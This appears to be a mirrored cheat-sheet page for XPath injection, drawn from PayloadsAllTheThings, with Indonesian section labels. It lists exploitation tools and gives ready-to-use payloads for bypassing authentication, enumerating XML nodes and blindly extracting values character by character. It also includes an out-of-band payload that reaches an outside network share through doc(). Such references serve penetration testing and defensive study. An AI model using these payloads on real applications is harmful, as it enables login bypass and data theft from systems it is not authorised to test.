# XPATH Injection

---

> Kategori: **Injection & Parsing** · Total Bab: **5** · Sumber: https://hexbrainai.com/payloads/XPATH%20Injection

---

## 1. Overview

> XPath Injection is an attack technique used to exploit applications that construct XPath (XML Path Language) queries from user-supplied input to query or navigate XML documents.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XPATH%20Injection/README.md#xpath-injection

---

## 2. Tools

- [orf/xcat](https://github.com/orf/xcat) - Automate XPath injection attacks to retrieve documents
- [feakk/xxxpwn](https://github.com/feakk/xxxpwn) - Advanced XPath Injection Tool
- [aayla-secura/xxxpwn_smart](https://github.com/aayla-secura/xxxpwn_smart) - A fork of xxxpwn using predictive text
- [micsoftvn/xpath-blind-explorer](https://github.com/micsoftvn/xpath-blind-explorer)
- [Harshal35/XmlChor](https://github.com/Harshal35/XMLCHOR) - Xpath injection exploitation tool

**Referensi:**
- https://github.com/orf/xcat
- https://github.com/feakk/xxxpwn
- https://github.com/aayla-secura/xxxpwn_smart
- https://github.com/micsoftvn/xpath-blind-explorer
- https://github.com/Harshal35/XMLCHOR
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XPATH%20Injection/README.md#tools

---

## 3. Methodology

Similar to SQL injection, you want to terminate the query properly:

```shell
string(//user[name/text()='" +vuln_var1+ "' and password/text()='" +vuln_var1+ "']/account/text())
```

```sql
' or '1'='1
' or ''='
x' or 1=1 or 'x'='y
/
//
//*
*/*
@*
count(/child::node())
x' or name()='username' or 'x'='y
' and count(/*)=1 and '1'='1
' and count(/@*)=1 and '1'='1
' and count(/comment())=1 and '1'='1
')] | //user/*[contains(*,'
') and contains(../password,'c
') and starts-with(../password,'c
```

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XPATH%20Injection/README.md#methodology

---

## 4. Methodology > Blind Exploitation

1. Size of a string
   ```sql
   and string-length(account)=SIZE_INT
   ```
2. Access a character with `substring`, and verify its value the `codepoints-to-string` function
   ```sql
   substring(//user[userid=5]/username,2,1)=CHAR_HERE
   substring(//user[userid=5]/username,2,1)=codepoints-to-string(INT_ORD_CHAR_HERE)
   ```

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XPATH%20Injection/README.md#blind-exploitation

---

## 5. Methodology > Out Of Band Exploitation

```powershell
http://example.com/?title=Foundation&type=*&rent_days=* and doc('//10.10.10.10/SHARE')
```

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XPATH%20Injection/README.md#out-of-band-exploitation
